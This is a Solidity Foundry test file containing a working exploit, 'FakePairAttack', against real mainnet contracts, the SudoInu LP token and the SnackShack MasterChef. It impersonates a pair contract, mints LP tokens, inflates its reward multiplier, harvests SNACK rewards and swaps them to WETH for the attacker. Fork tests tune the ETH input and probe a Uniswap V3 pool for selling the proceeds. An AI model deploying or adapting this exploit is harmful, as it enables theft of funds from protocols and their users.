// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test, console2} from "forge-std/Test.sol";

interface IERC20 { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); function approve(address,uint256) external returns(bool); }
interface ISudoInuLP { function onOwnershipTransfer(address) external; function approveTransferrer(address, address[] calldata) external; function balanceOf(address) external view returns(uint256); function totalSupply() external view returns(uint256); }
interface ISnackShack {
    struct UserInfo { uint256 amount; int256 rewardDebt; uint64 depositTimestamp; uint64 prevElapsed; }
    function massUpdatePools(uint256[] calldata) external;
    function deposit(uint256,uint256,address,bytes calldata) external payable;
    function harvest(uint256,address) external;
    function pendingSnacks(uint256,address) external view returns(uint256);
    function userInfo(uint256,address) external view returns(UserInfo memory);
    function userMultiplier(uint256,address) external view returns(uint256);
    function poolInfo(uint256) external view returns(uint256,uint128,uint64,uint64);
}
interface IUniPair { function getReserves() external view returns(uint112,uint112,uint32); function swap(uint256,uint256,address,bytes calldata) external; }
interface IV3Pool {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data) external returns (int256 amount0, int256 amount1);
    function slot0() external view returns (uint160 sqrtPriceX96, int24 tick, uint16, uint16, uint16, uint8, bool);
    function liquidity() external view returns (uint128);
}

contract FakePairAttack {
    address constant LP_SELL = 0x8B6c5715a7C97E7ADf6a605351dDbd299F4EADA9;
    address constant SELL_CTRL = 0x9734059E17dFBa0bF071D26d063960c977E21565;
    address constant MC = 0x32E9BB1E0E03fdaC8131De202Be2f55AceDB349f;
    address constant SNACK = 0x93b743Fb12a2677adB13093f8eA8464A436DA008;
    address constant PAIR_SNACK_WETH = 0xe9E3803B70037BA6606F91b1be3065665D58E57E;
    address constant PAIR_XMON_SNACK = 0x6cca892667b10EebcE01e9302348EFAdEf51326C;
    address constant PAIR_XMON_WETH = 0x4bacAaAbe3e96959ddf3269D3092D5cea88fEFe9;
    address constant XMON = 0x3aaDA3e213aBf8529606924d8D1c55CbDc70Bf74;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant SUDOINU_NFT = 0xA78c124B4F7368adDE6a74D32eD9C369fe016F20;
    address public immutable owner;
    event Log(string key, uint256 val);
    constructor() { owner = msg.sender; }
    function nft() external pure returns (address) { return SUDOINU_NFT; }
    function factory() external pure returns (address) { return 0xb16c1342E617A5B6E4b631EB114483FDB289c0A4; }
    function poolType() external pure returns (uint8) { return 2; }
    function bondingCurve() external pure returns (address) { return 0x432f962D8209781da23fB37b6B59ee15dE7d9841; }
    function getAllHeldIds() external pure returns (uint256[] memory) { return new uint256[](0); }
    function changeFee(uint96) external {}
    function changeDelta(uint128) external {}
    function changeSpotPrice(uint128) external {}
    function transferOwnership(address) external {}
    receive() external payable {}

    function attack(uint256 splitBps, bool massAll) external payable returns (uint256 snackOut, uint256 wethOut) {
        require(msg.sender == owner, "owner");
        uint256 ethIn = msg.value;
        ISudoInuLP(LP_SELL).onOwnershipTransfer(address(this));
        uint256 lpAmt = ISudoInuLP(LP_SELL).balanceOf(address(this));
        emit Log("lp_minted", lpAmt);
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "eth return");
        address[] memory pairs = new address[](1);
        pairs[0] = address(this);
        ISudoInuLP(LP_SELL).approveTransferrer(SELL_CTRL, pairs);
        if (massAll) {
            uint256[] memory pids = new uint256[](6);
            for (uint256 i = 0; i < 6; i++) pids[i] = i;
            ISnackShack(MC).massUpdatePools(pids);
        } else {
            uint256[] memory pids = new uint256[](1);
            pids[0] = 4;
            ISnackShack(MC).massUpdatePools(pids);
        }
        emit Log("mc_snack_after_mass", IERC20(SNACK).balanceOf(MC));
        ISnackShack(MC).deposit(4, lpAmt, address(this), abi.encode(pairs));
        ISnackShack.UserInfo memory ui = ISnackShack(MC).userInfo(4, address(this));
        emit Log("multiplier_after_deposit", ISnackShack(MC).userMultiplier(4, address(this)));
        emit Log("rewardDebt", uint256(ui.rewardDebt));
        emit Log("pending_snack", ISnackShack(MC).pendingSnacks(4, address(this)));
        ISnackShack(MC).harvest(4, address(this));
        snackOut = IERC20(SNACK).balanceOf(address(this));
        emit Log("snack_harvested", snackOut);
        uint256 toPair5 = snackOut * splitBps / 10000;
        uint256 toPair0 = snackOut - toPair5;
        if (toPair5 > 0) {
            IERC20(SNACK).transfer(PAIR_SNACK_WETH, toPair5);
            (uint112 r0, uint112 r1,) = IUniPair(PAIR_SNACK_WETH).getReserves();
            uint256 out = uint256(toPair5) * 997 * uint256(r1) / (uint256(r0) * 1000 + uint256(toPair5) * 997);
            IUniPair(PAIR_SNACK_WETH).swap(0, out, address(this), "");
        }
        if (toPair0 > 0) {
            IERC20(SNACK).transfer(PAIR_XMON_SNACK, toPair0);
            (uint112 r0, uint112 r1,) = IUniPair(PAIR_XMON_SNACK).getReserves();
            uint256 xmonOut = uint256(toPair0) * 997 * uint256(r0) / (uint256(r1) * 1000 + uint256(toPair0) * 997);
            IUniPair(PAIR_XMON_SNACK).swap(xmonOut, 0, address(this), "");
            IERC20(XMON).transfer(PAIR_XMON_WETH, xmonOut);
            (uint112 x0, uint112 x1,) = IUniPair(PAIR_XMON_WETH).getReserves();
            uint256 out2 = uint256(xmonOut) * 997 * uint256(x1) / (uint256(x0) * 1000 + uint256(xmonOut) * 997);
            IUniPair(PAIR_XMON_WETH).swap(0, out2, address(this), "");
        }
        wethOut = IERC20(WETH).balanceOf(address(this));
        emit Log("weth_out", wethOut);
        IERC20(WETH).transfer(owner, wethOut);
    }
}

contract V3Seller {
    address constant SNACK = 0x93b743Fb12a2677adB13093f8eA8464A436DA008;
    address constant POOL = 0xFedd29196f3fF19A957227070D703bbD26024FF9;
    function sell(uint256 amt) external {
        IV3Pool(POOL).swap(address(this), true, int256(amt), 4295128740, "");
    }
    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        require(msg.sender == POOL, "cb");
        if (amount0Delta > 0) {
            IERC20(SNACK).transfer(POOL, uint256(amount0Delta));
        }
    }
    receive() external payable {}
}

contract FreshTest is Test {
    address constant LP_SELL = 0x8B6c5715a7C97E7ADf6a605351dDbd299F4EADA9;
    address constant MC = 0x32E9BB1E0E03fdaC8131De202Be2f55AceDB349f;
    address constant SNACK = 0x93b743Fb12a2677adB13093f8eA8464A436DA008;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant PAIR5 = 0xe9E3803B70037BA6606F91b1be3065665D58E57E;
    address constant PAIR0 = 0x6cca892667b10EebcE01e9302348EFAdEf51326C;
    address constant PAIRXW = 0x4bacAaAbe3e96959ddf3269D3092D5cea88fEFe9;
    address constant V3POOL = 0xFedd29196f3fF19A957227070D703bbD26024FF9;
    address constant ATTACKER = address(0xA11CE);

    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_URL"), 26739841);
        vm.deal(ATTACKER, 100 ether);
    }

    function _res(address p) internal view returns (uint112 r0, uint112 r1) { (r0,r1,) = IUniPair(p).getReserves(); }

    function test_fresh_1_6() public {
        console2.log("MC snack before", IERC20(SNACK).balanceOf(MC));
        uint256 g0 = gasleft();
        vm.prank(ATTACKER);
        FakePairAttack a = new FakePairAttack();
        uint256 deployGas = g0 - gasleft();
        uint256 g1 = gasleft();
        vm.prank(ATTACKER);
        (uint256 snackOut, uint256 wethOut) = a.attack{value: 1.6 ether}(8600, true);
        uint256 attackGas = g1 - gasleft();
        console2.log("deployGas", deployGas);
        console2.log("attackGas", attackGas);
        console2.log("snackOut", snackOut);
        console2.log("wethOut", wethOut);
        console2.log("MC snack after", IERC20(SNACK).balanceOf(MC));
        console2.log("attacker weth", IERC20(WETH).balanceOf(ATTACKER));
        (uint112 r50, uint112 r51) = _res(PAIR5);
        (uint112 r00, uint112 r01) = _res(PAIR0);
        (uint112 rx0, uint112 rx1) = _res(PAIRXW);
        console2.log("pair5 r0", uint256(r50));
        console2.log("pair5 r1", uint256(r51));
        console2.log("pair0 r0", uint256(r00));
        console2.log("pair0 r1", uint256(r01));
        console2.log("pairXW r0", uint256(rx0));
        console2.log("pairXW r1", uint256(rx1));
    }

    function test_fresh_1_71_full() public {
        vm.prank(ATTACKER);
        FakePairAttack a = new FakePairAttack();
        vm.prank(ATTACKER);
        try a.attack{value: 1.71 ether}(8600, true) returns (uint256 snackOut, uint256 wethOut) {
            console2.log("full snackOut", snackOut);
            console2.log("full wethOut", wethOut);
            console2.log("MC snack after", IERC20(SNACK).balanceOf(MC));
        } catch (bytes memory reason) {
            console2.log("1.71 failed");
            console2.logBytes(reason);
        }
    }

    function test_fresh_1_70_full() public {
        vm.prank(ATTACKER);
        FakePairAttack a = new FakePairAttack();
        vm.prank(ATTACKER);
        try a.attack{value: 1.70 ether}(8600, true) returns (uint256 snackOut, uint256 wethOut) {
            console2.log("1.70 snackOut", snackOut);
            console2.log("1.70 wethOut", wethOut);
            console2.log("MC snack after", IERC20(SNACK).balanceOf(MC));
        } catch (bytes memory reason) {
            console2.log("1.70 failed");
            console2.logBytes(reason);
        }
    }

    function test_v3_probe() public {
        console2.log("v3 liquidity before", uint256(IV3Pool(V3POOL).liquidity()));
        console2.log("v3 snack bal", IERC20(SNACK).balanceOf(V3POOL));
        console2.log("v3 weth bal", IERC20(WETH).balanceOf(V3POOL));
        V3Seller s = new V3Seller();
        vm.prank(MC);
        IERC20(SNACK).transfer(address(s), 1_000_000e18);
        uint256 wethBefore = IERC20(WETH).balanceOf(address(s));
        try s.sell(1_000_000e18) {
            console2.log("v3 sell ok, weth out", IERC20(WETH).balanceOf(address(s)) - wethBefore);
        } catch (bytes memory reason) {
            console2.log("v3 sell reverted");
            console2.logBytes(reason);
        }
        console2.log("v3 liquidity after", uint256(IV3Pool(V3POOL).liquidity()));
        console2.log("v3 weth bal after", IERC20(WETH).balanceOf(V3POOL));
    }
}
